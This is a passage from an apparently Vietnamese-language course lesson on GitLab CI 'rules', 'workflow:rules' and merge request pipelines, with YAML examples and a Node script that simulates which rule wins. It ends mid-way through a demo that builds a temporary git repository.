<p><strong>Fresher — "Why does one push create two pipelines, and how do you fix it?"</strong> Sample answer: the branch has an open MR so the push updates both the branch and the MR; some job matches both; add <code>workflow:rules</code> that blocks the branch pipeline when <code>CI_OPEN_MERGE_REQUESTS</code> is set. <em>Follow-up:</em> "What do you lose with that pattern?" (tag pipelines, unless you add a line for tags). <em>Common mistake:</em> cancelling the extra pipeline by hand every time.</p>
<p><strong>1–2 years — "When does a <code>changes</code> job run unexpectedly, and when does it miss something?"</strong> Sample answer: new branches, tags and schedules have no reference so it is always true; branch pipelines compare with the branch head before this push so they can miss an earlier push; MR pipelines compare with the target branch. <em>Follow-up:</em> "Should a security scan be filtered?" (not unless a full scan makes up for it). <em>Common mistake:</em> believing <code>changes</code> always compares with <code>main</code>.</p>
<p><strong>3+ years — "Design run rules for a repository with production deploys and outside MRs."</strong> Sample answer: one shared <code>workflow</code> gate; test jobs that need no secrets run for MRs; deploys only from protected refs, with protected variables and runners and approval; fork MRs are read before being run in the parent; shared rules are versioned. <em>Follow-up:</em> "Why are <code>rules</code> not enough to protect secrets?" (an MR author can edit the CI file; the real fence is protected variables and permissions). <em>Common mistake:</em> treating <code>if: $CI_COMMIT_BRANCH == "main"</code> as access control.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b64</code>, save <code>mo-phong.mjs</code>, <code>vi-du-rules.gitlab-ci.yml</code>, <code>01-luat.mjs</code>; run <code>node 01-luat.mjs</code>.</li>
<li>Swap rule 1 and rule 2 in <code>vi-du-rules.gitlab-ci.yml</code>, guess which line changes, then run again.</li>
<li>Save <code>doi.gitlab-ci.yml</code>, <code>mot.gitlab-ci.yml</code>, <code>02-pipeline-doi.mjs</code>; run it. Add <code>- if: $CI_COMMIT_TAG</code> at the end of the gate in <code>mot.gitlab-ci.yml</code> and run again.</li>
<li>If your runner is up: do "Try it step by step" on the <code>labflow</code> project.</li>
</ol>
<p><strong>Done when:</strong> in step 2 the line for the nightly schedule becomes "rule 1 matched, job added, <code>when: manual</code>"; in step 3 the "push tag v1.2.0" line of <code>mot.gitlab-ci.yml</code> goes from 0 to 1 pipeline.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">rules</span><span class="v">A job's list of conditions; the first match wins.</span></div>
<div class="kv"><span class="k">workflow:rules</span><span class="v">The gate that decides whether a pipeline is created.</span></div>
<div class="kv"><span class="k">Merge request (MR)</span><span class="v">A proposal to merge one branch into another, with room for review.</span></div>
<div class="kv"><span class="k">Merge request pipeline</span><span class="v">A pipeline that runs when an MR is created or updated.</span></div>
<div class="kv"><span class="k">Duplicate pipeline</span><span class="v">One push creating both a branch and an MR pipeline.</span></div>
<div class="kv"><span class="k">changes</span><span class="v">A path condition, computed against a reference point.</span></div>
<div class="kv"><span class="k">Deprecated</span><span class="v">Still works but not for new code, like only/except.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li><code>workflow:rules</code> decides whether there is a pipeline, <code>rules</code> which jobs are in it; both at creation time.</li>
<li>The first matching rule wins; with no match the job vanishes without turning red.</li>
<li>MR pipelines have no <code>CI_COMMIT_BRANCH</code> and run on the source branch contents.</li>
<li>Duplicate pipelines are blocked with the <code>CI_OPEN_MERGE_REQUESTS</code> gate; remember a line for tags.</li>
<li><code>changes</code> only makes sense when you know its reference; for tags, schedules and new branches it is always true.</li>
<li><code>only/except</code> is deprecated: convert the whole file at once and compare behaviour before changing more.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/jobs/job_rules/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Specify when jobs run with rules</span><span class="lc-sub">if, changes, exists syntax and how to avoid duplicate pipelines.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/workflow/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — workflow</span><span class="lc-sub">The pattern for switching between branch and MR pipelines.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Merge request pipelines</span><span class="lc-sub">Prerequisites, fork MRs, protected resources.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/deprecated_keywords/" target="_blank" rel="noopener">
  <span class="lc-ico">🗃️</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Deprecated keywords</span><span class="lc-sub">only/except: status and old behaviour.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files (CVE-2025-30066)</span><span class="lc-sub">A supply-chain incident in a changed-files detector.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.4 · rules và merge request</span>
<h2>GitLab quyết định hai lần trước khi chạy bất cứ lệnh nào: có tạo pipeline không, rồi pipeline đó gồm những job nào</h2>
<p class="lead">Bài này trả lời: vì sao push một lần lại ra hai pipeline, vì sao có job "biến mất", và làm sao cho job chạy đúng theo nhánh, tag, tệp thay đổi hay merge request. Học xong bạn đọc và viết được <code>rules</code>, <code>workflow:rules</code>, và chuyển được <code>only/except</code> cũ sang cách mới.</p>

<p>Tình huống tuần đầu thực tập: bạn mở một merge request (viết tắt MR: yêu cầu gộp nhánh của bạn vào nhánh khác, giống pull request bên GitHub), push thêm một commit, và thấy <strong>hai</strong> pipeline chạy song song, cùng job, cùng commit. Mentor nói: "Runner của đội đang xếp hàng vì chuyện này, sửa giúp". Bài này là cách sửa.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-1-2-kich-hoat">GitHub Actions 1.2 — Cái gì khởi động một lần chạy</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-1-5-bo-loc">1.5 — Bộ lọc</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-3-5-dieu-kien">3.5 — Điều kiện trong thực tế</a>: một sự kiện (push, pull request, lịch) khởi động workflow; bộ lọc nhánh/đường dẫn và <code>if:</code> quyết định cái gì được chạy. Bài này không giảng lại ý đó, chỉ nói chỗ GitLab khác: mọi thứ gom vào <code>rules</code>, luật khớp đầu tiên thắng, và một lần push có thể sinh hai pipeline.</p></div>

<p>Cần có sẵn: lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (project <code>labflow</code>, runner tag <code>jgc-lab</code>, thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>), cách đọc job ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>, và tag của runner ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>. Node 22 trở lên. Bên Jenkins, việc tương ứng là khối <code>when</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>).</p>

<h3>Liên tưởng: bảo vệ ở cổng và lễ tân từng phòng</h3>
<p>Hình dung một toà nhà. <strong>Bảo vệ ở cổng</strong> quyết định khách có được vào toà nhà không: đó là <code>workflow:rules</code>, quyết định có tạo <strong>pipeline</strong> (một lần chạy cả dây chuyền) hay không. <strong>Lễ tân từng phòng</strong> quyết định phòng mình có tiếp khách này không: đó là <code>rules</code> của từng <strong>job</strong> (một phần việc). Bảo vệ đã chặn thì lễ tân không bao giờ thấy khách.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">sự kiện</span><span class="lz-v">push nhánh, push tag, tạo hoặc cập nhật MR, lịch chạy, bấm nút New pipeline, gọi API.</span></div>
<div class="lz-layer"><span class="lz-k">workflow:rules</span><span class="lz-v">Cổng thứ nhất: có tạo pipeline không.</span></div>
<div class="lz-layer"><span class="lz-k">rules của từng job</span><span class="lz-v">Cổng thứ hai: job có mặt trong pipeline không, và chạy kiểu gì (tự chạy, chờ bấm…).</span></div>
<div class="lz-layer"><span class="lz-k">stages / needs</span><span class="lz-v">Chỉ sau đó mới tới thứ tự chạy (bài 6.2 và 7.1).</span></div>
</div>
<p>Điểm quan trọng nhất của cả bài: hai cổng này được xét <strong>lúc tạo pipeline</strong>, trước khi có runner nào nhận việc. Vì vậy chúng không thể dựa vào thứ chỉ sinh ra khi job chạy (tệp do job trước tạo, biến dotenv).</p>

<h3>Biến cho biết "chuyện gì vừa xảy ra"</h3>
<p>Luật của bạn đọc các <strong>biến dựng sẵn</strong> (GitLab tự đặt giá trị). Ba biến trong bảng dưới đây đủ cho gần hết công việc hằng ngày:</p>
<table>
<thead><tr><th>Tình huống</th><th><code>CI_PIPELINE_SOURCE</code> (nguồn sinh pipeline)</th><th><code>CI_COMMIT_BRANCH</code></th><th><code>CI_COMMIT_TAG</code></th></tr></thead>
<tbody>
<tr><td>push lên một nhánh</td><td><code>push</code></td><td>tên nhánh</td><td>không có</td></tr>
<tr><td>push một Git tag (nhãn phiên bản như <code>v1.2.0</code>)</td><td><code>push</code></td><td>không có</td><td>tên tag</td></tr>
<tr><td>tạo hoặc cập nhật MR</td><td><code>merge_request_event</code></td><td><strong>không có</strong></td><td>không có</td></tr>
<tr><td>pipeline theo lịch trên một nhánh</td><td><code>schedule</code></td><td>tên nhánh</td><td>không có</td></tr>
<tr><td>bấm New pipeline trên web, chọn một nhánh</td><td><code>web</code></td><td>tên nhánh</td><td>không có</td></tr>
</tbody>
</table>
<p>Hai biến nữa hay dùng: <code>CI_DEFAULT_BRANCH</code> là tên nhánh mặc định (thường là <code>main</code>). <code>CI_OPEN_MERGE_REQUESTS</code> liệt kê các MR đang mở lấy nhánh hiện tại làm nguồn; chỉ có khi nhánh có MR đi kèm. Muốn biết nhánh đích trong pipeline MR, dùng <code>CI_MERGE_REQUEST_TARGET_BRANCH_NAME</code>.</p>

<h3>rules: đọc từ trên xuống, luật khớp đầu tiên thắng</h3>
<p><code>rules</code> là một danh sách. GitLab xét từng dòng theo thứ tự. Gặp dòng đầu tiên đúng thì dừng, không đọc tiếp. <strong>Không dòng nào đúng thì job không được thêm vào pipeline.</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">xét luật tiếp theo</span><span class="lz-d">Một luật có thể gồm if, changes, exists. Có nhiều thứ trong cùng một luật thì phải đúng HẾT (AND).</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">khớp thì dừng</span><span class="lz-d">Lấy when của luật đó. Luật không ghi when thì dùng when của job, mặc định on_success.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">when: never</span><span class="lz-d">Job bị loại. Đây là cách viết "trừ trường hợp này".</span></div>
<div class="lz-step"><span class="lz-k">Hết danh sách</span><span class="lz-t">không khớp gì</span><span class="lz-d">Job không có mặt. Không đỏ, không xám: đơn giản là không tồn tại.</span></div>
</div>
<p>Ví dụ: job "deploy thử" không bao giờ chạy theo lịch, chờ người bấm khi ở <code>main</code>, và tự chạy khi đẩy tag đúng dạng phiên bản. Lưu thành <code>vi-du-rules.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">deploy-thu:
  script:
    - echo "deploy thu"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
      allow_failure: true
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<p>Cách đọc biểu thức <code>if</code>:</p>
<table>
<thead><tr><th>Viết</th><th>Nghĩa</th></tr></thead>
<tbody>
<tr><td><code>$A == "x"</code>, <code>$A != "x"</code></td><td>bằng / khác; phân biệt hoa thường; biến đứng bên trái</td></tr>
<tr><td><code>$A =~ /^v/</code>, <code>$A !~ /^v/</code></td><td>khớp / không khớp biểu thức chính quy (mẫu so chuỗi), cú pháp RE2; thêm <code>i</code> sau dấu gạch để bỏ qua hoa thường</td></tr>
<tr><td><code>$A</code></td><td>biến có được khai và không rỗng</td></tr>
<tr><td><code>$A == null</code>, <code>$A == ""</code></td><td>chưa khai / khai nhưng rỗng</td></tr>
<tr><td><code>&amp;&amp;</code>, <code>||</code>, <code>( )</code></td><td>và / hoặc; <code>&amp;&amp;</code> được tính trước <code>||</code>; ngoặc đổi thứ tự</td></tr>
</tbody>
</table>
<p>Hai dấu <code>^</code> (đầu chuỗi) và <code>$</code> (cuối chuỗi) rất đáng nhớ. Thiếu chúng thì mẫu chỉ cần khớp một đoạn: bạn sẽ thấy tag <code>v1.2.0-rc1</code> (bản thử) bị loại <em>nhờ có</em> dấu <code>$</code> cuối.</p>

<h3>Chạy bộ mô phỏng: luật nào thắng</h3>
<p>Máy soạn bài không có GitLab, nên tôi viết một mô hình nhỏ bằng Node. Nó đọc đúng tệp YAML ở trên bằng <code>js-yaml</code> và áp các quy tắc đã nêu. Nó <strong>bỏ qua</strong>: <code>include</code>, <code>extends</code>, <code>needs</code>, <code>exists</code>, toán tử <code>!</code>, quyền của người bấm; biểu thức chính quy dùng bộ máy của JavaScript chứ không phải RE2. Tạo thư mục <code>jgc-lab/b64</code>, lưu tệp sau là <code>mo-phong.mjs</code>. Mọi demo trong bài dùng chung nó, bạn chỉ cần chép, chưa cần hiểu từng dòng:</p>
<pre><code class="language-javascript">// Mô hình nhỏ về cách GitLab chọn pipeline và job. KHÔNG phải GitLab: chỉ các quy tắc dùng trong bài.
const TOKEN = /&#92;s*(&amp;&amp;|&#92;|&#92;||==|!=|=~|!~|&#92;(|&#92;)|&#92;$&#92;w+|"[^"]*"|'[^']*'|&#92;/(?:&#92;&#92;.|[^/&#92;&#92;])*&#92;/i?|null)/y;

export function evalIf(expr, vars) {
  const tokens = [];
  TOKEN.lastIndex = 0;
  while (TOKEN.lastIndex &lt; expr.trimEnd().length) {
    const m = TOKEN.exec(expr);
    if (!m) throw new Error(&#96;không đọc được biểu thức: &#36;{expr}&#96;);
    tokens.push(m[1]);
  }
  const value = (t) =&gt; (t === 'null' ? null : t[0] === '$' ? (vars[t.slice(1)] ?? null) : t.slice(1, -1));
  const atom = () =&gt; {
    const left = tokens.shift();
    if (left === '(') { const v = or(); tokens.shift(); return v; }
    const op = tokens[0];
    if (!['==', '!=', '=~', '!~'].includes(op)) return Boolean(value(left)); // có khai và không rỗng
    tokens.shift();
    const right = tokens.shift();
    if (op === '==') return value(left) === value(right);
    if (op === '!=') return value(left) !== value(right);
    const end = right.lastIndexOf('/');
    const hit = new RegExp(right.slice(1, end), right.slice(end + 1)).test(value(left) ?? '');
    return op === '=~' ? hit : !hit;
  };
  const and = () =&gt; { let v = atom(); while (tokens[0] === '&amp;&amp;') { tokens.shift(); v = atom() &amp;&amp; v; } return v; };
  const or = () =&gt; { let v = and(); while (tokens[0] === '||') { tokens.shift(); v = and() || v; } return v; };
  return or();
}

export function globToRegExp(glob) {
  const body = glob.replace(/&#92;*&#92;*&#92;/|&#92;*&#92;*|&#92;*|[.+^&#36;{}()|[&#92;]&#92;&#92;]/g, (s) =&gt;
    s === '**/' ? '(?:.*/)?' : s === '**' ? '.*' : s === '*' ? '[^/]*' : '&#92;&#92;' + s);
  return new RegExp(&#96;^&#36;{body}$&#96;);
}

// ctx.changed = null nghĩa là "GitLab không có gì để so" =&gt; changes đúng
function ruleMatches(rule, ctx) {
  if (rule.if &amp;&amp; !evalIf(rule.if, ctx.vars)) return false;
  if (rule.changes &amp;&amp; ctx.changed) {
    const globs = rule.changes.paths ?? rule.changes;
    if (!globs.some((g) =&gt; ctx.changed.some((f) =&gt; globToRegExp(g).test(f)))) return false;
  }
  return true;
}

// Luật khớp đầu tiên thắng; trả về vị trí (từ 1) và luật đó
export function firstMatch(rules, ctx) {
  const i = rules.findIndex((r) =&gt; ruleMatches(r, ctx));
  return i &lt; 0 ? null : { number: i + 1, rule: rules[i] };
}

const GLOBAL = ['stages', 'default', 'variables', 'include', 'workflow'];

function refMatches(ref, vars) {
  if (ref === 'merge_requests') return vars.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (vars.CI_PIPELINE_SOURCE === 'merge_request_event') return false;
  if (ref === 'branches') return Boolean(vars.CI_COMMIT_BRANCH);
  if (ref === 'tags') return Boolean(vars.CI_COMMIT_TAG);
  if (ref === 'schedules') return vars.CI_PIPELINE_SOURCE === 'schedule';
  return ref === (vars.CI_COMMIT_BRANCH ?? vars.CI_COMMIT_TAG); // một tên ref cụ thể
}

function jobState(job, ctx, hasWorkflow) {
  if (job.rules) {
    const m = firstMatch(job.rules, ctx);
    const when = m &amp;&amp; (m.rule.when ?? job.when ?? 'on_success');
    return !m || when === 'never' ? null : when;
  }
  // Không có rules: dùng only/except. Không có workflow:rules thì mặc định giữ job ngoài pipeline MR.
  const isMr = ctx.vars.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (job.only &amp;&amp; !job.only.some((r) =&gt; refMatches(r, ctx.vars))) return null;
  if (job.except?.some((r) =&gt; refMatches(r, ctx.vars))) return null;
  if (!job.only &amp;&amp; isMr &amp;&amp; !hasWorkflow) return null;
  return job.when ?? 'on_success';
}

// Trả về null khi không tạo pipeline, ngược lại là danh sách job
export function plan(config, ctx) {
  const wf = config.workflow?.rules;
  if (wf) {
    const m = firstMatch(wf, ctx);
    if (!m || m.rule.when === 'never') return null;
  }
  const jobs = [];
  for (const [name, job] of Object.entries(config)) {
    if (GLOBAL.includes(name) || name.startsWith('.')) continue;
    const when = jobState(job, ctx, Boolean(wf));
    if (when) jobs.push(when === 'on_success' ? name : &#96;&#36;{name} (&#36;{when})&#96;);
  }
  return jobs.length ? jobs : null;
}

const base = { CI_DEFAULT_BRANCH: 'main' };
const branch = (name, source = 'push', extra = {}) =&gt; ({ vars: { ...base, CI_PIPELINE_SOURCE: source, CI_COMMIT_BRANCH: name, ...extra } });
const MR = { CI_OPEN_MERGE_REQUESTS: 'nhom/labflow!1' };

// Một hành động của bạn có thể sinh NHIỀU ứng viên pipeline
export const EVENTS = {
  'push vào main': [['nhánh', branch('main')]],
  'push nhánh tính năng, chưa có MR': [['nhánh', branch('feat/a')]],
  'push nhánh đang có MR mở': [
    ['nhánh', branch('feat/a', 'push', MR)],
    ['MR', { vars: { ...base, CI_PIPELINE_SOURCE: 'merge_request_event', CI_MERGE_REQUEST_TARGET_BRANCH_NAME: 'main', ...MR } }],
  ],
  'push tag v1.2.0': [['tag', { vars: { ...base, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0' } }]],
  'lịch chạy đêm trên main': [['lịch', branch('main', 'schedule')]],
};

export function report(config, events = EVENTS) {
  for (const [event, candidates] of Object.entries(events)) {
    const made = candidates.map(([kind, ctx]) =&gt; [kind, plan(config, ctx)]).filter(([, jobs]) =&gt; jobs);
    console.log(&#96;&#36;{event}: &#36;{made.length} pipeline&#96;);
    for (const [kind, jobs] of made) console.log(&#96;    [&#36;{kind}] &#36;{jobs.join(', ')}&#96;);
  }
}</code></pre>
<p>Tệp <code>01-luat.mjs</code> hỏi mô hình "với tình huống này thì luật nào thắng":</p>
<pre><code class="language-javascript">// Luật nào thắng? Đọc vi-du-rules.gitlab-ci.yml và thử năm tình huống.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { firstMatch } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules');
const config = yaml.load(fs.readFileSync(new URL('./vi-du-rules.gitlab-ci.yml', import.meta.url), 'utf8'));
const cases = {
  'push main': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: 'main' },
  'lịch đêm trên main': { CI_PIPELINE_SOURCE: 'schedule', CI_COMMIT_BRANCH: 'main' },
  'push nhánh feat/a': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: 'feat/a' },
  'push tag v1.2.0': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0' },
  'push tag v1.2.0-rc1': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0-rc1' },
};
for (const [name, vars] of Object.entries(cases)) {
  const m = firstMatch(config['deploy-thu'].rules, { vars: { CI_DEFAULT_BRANCH: 'main', ...vars } });
  const result = !m ? 'không luật nào khớp =&gt; KHÔNG có job'
    : m.rule.when === 'never' ? &#96;luật &#36;{m.number} khớp, when: never =&gt; KHÔNG có job&#96;
      : &#96;luật &#36;{m.number} khớp =&gt; có job, when: &#36;{m.rule.when ?? 'on_success'}&#96;;
  console.log(&#96;&#36;{name.padEnd(22)}&#36;{result}&#96;);
}</code></pre>
<p>Chạy <code>node 01-luat.mjs</code>. Output trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules
push main             luật 2 khớp =&gt; có job, when: manual
lịch đêm trên main    luật 1 khớp, when: never =&gt; KHÔNG có job
push nhánh feat/a     không luật nào khớp =&gt; KHÔNG có job
push tag v1.2.0       luật 3 khớp =&gt; có job, when: on_success
push tag v1.2.0-rc1   không luật nào khớp =&gt; KHÔNG có job</div>
<p>Đọc kỹ dòng 2: lịch đêm cũng ở nhánh <code>main</code>, tức là luật 2 cũng đúng. Nhưng luật 1 đứng trước nên nó thắng. Đảo thứ tự hai luật thì job deploy sẽ hiện ra trong pipeline đêm. <strong>Thứ tự là một phần của ý nghĩa.</strong></p>

<h3>when và allow_failure: job có mặt rồi thì chạy kiểu gì</h3>
<table>
<thead><tr><th><code>when</code></th><th>Job chạy khi</th></tr></thead>
<tbody>
<tr><td><code>on_success</code> (mặc định)</td><td>không job nào ở stage trước bị hỏng</td></tr>
<tr><td><code>on_failure</code></td><td>có job ở stage trước bị hỏng</td></tr>
<tr><td><code>always</code></td><td>bất kể stage trước thế nào</td></tr>
<tr><td><code>manual</code></td><td>chờ người bấm nút chạy</td></tr>
<tr><td><code>delayed</code></td><td>sau khoảng thời gian ghi ở <code>start_in</code></td></tr>
<tr><td><code>never</code></td><td>không bao giờ (dùng trong <code>rules</code> và <code>workflow:rules</code>)</td></tr>
</tbody>
</table>
<p><code>allow_failure</code> (cho phép hỏng mà pipeline vẫn đi tiếp) có mặc định dễ nhầm với job bấm tay:</p>
<ul>
<li><code>when: manual</code> viết <strong>ở cấp job</strong>: mặc định <code>allow_failure: true</code>, pipeline đi tiếp, không đợi ai.</li>
<li><code>when: manual</code> viết <strong>trong <code>rules</code></strong>: mặc định <code>allow_failure: false</code>, pipeline dừng lại ở đó chờ người bấm.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — chuyển <code>when: manual</code> vào trong <code>rules</code> làm pipeline "kẹt".</strong> Bạn dọn tệp, đưa <code>when: manual</code> từ cấp job vào <code>rules</code> cho gọn. Từ đó các stage sau không chạy cho tới khi có người bấm. Cách tránh: ghi rõ <code>allow_failure</code> theo ý bạn. Nút deploy tuỳ chọn thì <code>true</code>; cổng bắt buộc phải duyệt thì <code>false</code>.</p></div>
<p>Một luật còn đặt được biến riêng cho trường hợp của nó bằng <code>rules:variables</code>. Đoạn minh hoạ (không chạy trong bài, bộ mô phỏng không xử lý biến này):</p>
<pre><code class="language-yaml">build:
  script:
    - echo "build cho $MOI_TRUONG"
  variables:
    MOI_TRUONG: thu
  rules:
    - if: $CI_COMMIT_TAG
      variables:
        MOI_TRUONG: that
    - if: $CI_COMMIT_BRANCH</code></pre>

<h3>Dấu nháy: lỗi làm hỏng cả tệp</h3>
<p>YAML đọc tệp trước khi GitLab đọc luật. Nếu bọc nháy thì phải bọc <strong>cả biểu thức</strong>. Đường dẫn bắt đầu bằng <code>*</code> phải để trong nháy, vì trong YAML dấu <code>*</code> đầu giá trị nghĩa là "trỏ tới anchor" (đoạn đã đặt tên để dùng lại). Chạy thật với <code>js-yaml</code>:</p>
<pre><code class="language-javascript">// Hai lỗi dấu nháy làm hỏng cả tệp trước khi luật nào được xét.
import yaml from 'js-yaml';

const samples = {
  'nháy chỉ bọc biến': 'rules:&#92;n  - if: "$CI_COMMIT_BRANCH" == "main"&#92;n',
  'đường dẫn bắt đầu bằng * không nháy': 'rules:&#92;n  - changes:&#92;n      - *.md&#92;n',
  'viết đúng': 'rules:&#92;n  - if: $CI_COMMIT_BRANCH == "main"&#92;n  - changes:&#92;n      - "*.md"&#92;n',
};
for (const [name, text] of Object.entries(samples)) {
  try {
    yaml.load(text);
    console.log(&#96;&#36;{name}: đọc được&#96;);
  } catch (e) {
    console.log(&#96;&#36;{name}: LỖI — &#36;{e.reason}&#96;);
  }
}</code></pre>
<div class="out">nháy chỉ bọc biến: LỖI — bad indentation of a mapping entry
đường dẫn bắt đầu bằng * không nháy: LỖI — unidentified alias ".md"
viết đúng: đọc được</div>
<p>Câu chữ lỗi trên GitLab sẽ khác, nhưng nguyên nhân giống nhau. Soát bằng CI Lint trước khi push (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>).</p>

<h3>Theo nhánh, theo tag, theo tệp thay đổi</h3>
<ul>
<li>Chỉ <code>main</code>: <code>if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH</code>.</li>
<li>Mọi nhánh <code>release/…</code>: <code>if: $CI_COMMIT_BRANCH =~ /^release&#92;//</code>.</li>
<li>Chỉ tag phiên bản: <code>if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code> (xem cách đặt tag ở <a href="/courses/git/learn?lessonSlug=git-7-2-tag-semver">Git 7.2</a>).</li>
<li>Chỉ khi vài tệp đổi: <code>changes:</code> kèm danh sách mẫu đường dẫn.</li>
<li>Chỉ khi repo <em>có</em> một tệp: <code>exists:</code>, ví dụ <code>exists: [Dockerfile]</code>. Nó không nhìn thấy artifact, vì luật được xét trước khi job nào chạy.</li>
</ul>
<p>Mẫu đường dẫn: <code>*</code> khớp trong một thư mục, <code>**/</code> đi xuyên nhiều cấp, <code>src/**/*</code> là mọi tệp dưới <code>src</code>. Không viết <code>./</code> ở đầu. Mỗi mục <code>changes</code> hoặc <code>exists</code> được tối đa 50 mẫu. Trong một danh sách, chỉ cần <strong>một</strong> mẫu khớp (OR).</p>

<h3>changes so với cái gì? Đây là chỗ hay sai nhất</h3>
<p>"Tệp thay đổi" luôn là thay đổi <em>so với một mốc</em>. Theo tài liệu:</p>
<table>
<thead><tr><th>Loại pipeline</th><th>So với</th></tr></thead>
<tbody>
<tr><td>nhánh</td><td>đầu nhánh trước lần push này (một push nhiều commit thì tính cả các commit đó)</td></tr>
<tr><td>merge request</td><td>nhánh đích của MR</td></tr>
<tr><td>nhánh mới đẩy lần đầu, tag, lịch, chạy tay</td><td>không có mốc ⇒ <code>changes</code> <strong>luôn đúng</strong></td></tr>
</tbody>
</table>
<p>Tài liệu viết gọn là "commit trước đó trên nhánh". Đừng hiểu thành "chỉ xét commit cuối". Ví dụ đầu nhánh trên GitLab đang là <code>A</code>, bạn commit <code>B</code> (sửa <code>src/</code>) và <code>C</code> (sửa ghi chú) rồi push một lần:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Trước push</span><span class="lz-t">đầu nhánh là A</span><span class="lz-d">Đây là mốc so.</span></div><div class="lz-step"><span class="lz-k">Một lần push</span><span class="lz-t">thêm B và C</span><span class="lz-d">B sửa <code>src/</code>, C sửa ghi chú.</span></div><div class="lz-step"><span class="lz-k">GitLab so</span><span class="lz-t">từ A tới C</span><span class="lz-d">Thấy cả hai tệp nên <code>smoke</code> chạy. Nếu chỉ so B với C (<code>HEAD~1</code>) thì đã sót.</span></div></div>
<p><code>04-changes.mjs</code> dựng một kho git thật trong thư mục tạm: nhánh <code>feat/a</code>, lần push 1 sửa <code>src/server.mjs</code> (có lỗi), lần push 2 chỉ thêm ghi chú. Job <code>smoke</code> khai <code>changes: src/**/*</code>. Riêng mốc so của pipeline MR, tôi mô phỏng bằng <code>git diff main...HEAD</code> (so từ điểm hai nhánh tách ra). Với pipeline nhánh, demo dùng <code>HEAD~1</code>; cách đó chỉ đúng vì ở đây mỗi lần push có đúng một commit.</p>
<pre><code class="language-javascript">// Kho git thật trong thư mục tạm: mỗi loại pipeline so những tệp nào?
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { firstMatch } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — git là thật, cách chọn mốc so sánh theo docs.gitlab.com/ci/jobs/job_rules');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc64-'));
const git = (...args) =&gt; execFileSync('git', ['-C', dir, ...args], { encoding: 'utf8' }).trim();
const commit = (file, text, message) =&gt; {
  fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
  fs.writeFileSync(path.join(dir, file), text);
  git('add', '.');
  git('-c', 'user.name=lab', '-c', 'user.email=lab@example.com', 'commit', '-qm', message);
};

try {
  git('init', '-q', '-b', 'main');
  commit('src/server.mjs', 'v1&#92;n', 'ban dau');
  git('switch', '-qc', 'feat/a');
  commit('src/server.mjs', 'v2 co loi&#92;n', 'sua server'); // lần push 1
  commit('docs/ghi-chu.md', 'ghi chu&#92;n', 'them ghi chu'); // lần push 2, riêng

  const names = (range) =&gt; git('diff', '--name-only', range).split('&#92;n');
  const rules = [{ changes: ['src/**/*'] }];
  const rows = [
    ['nhánh mới đẩy lần đầu', null],
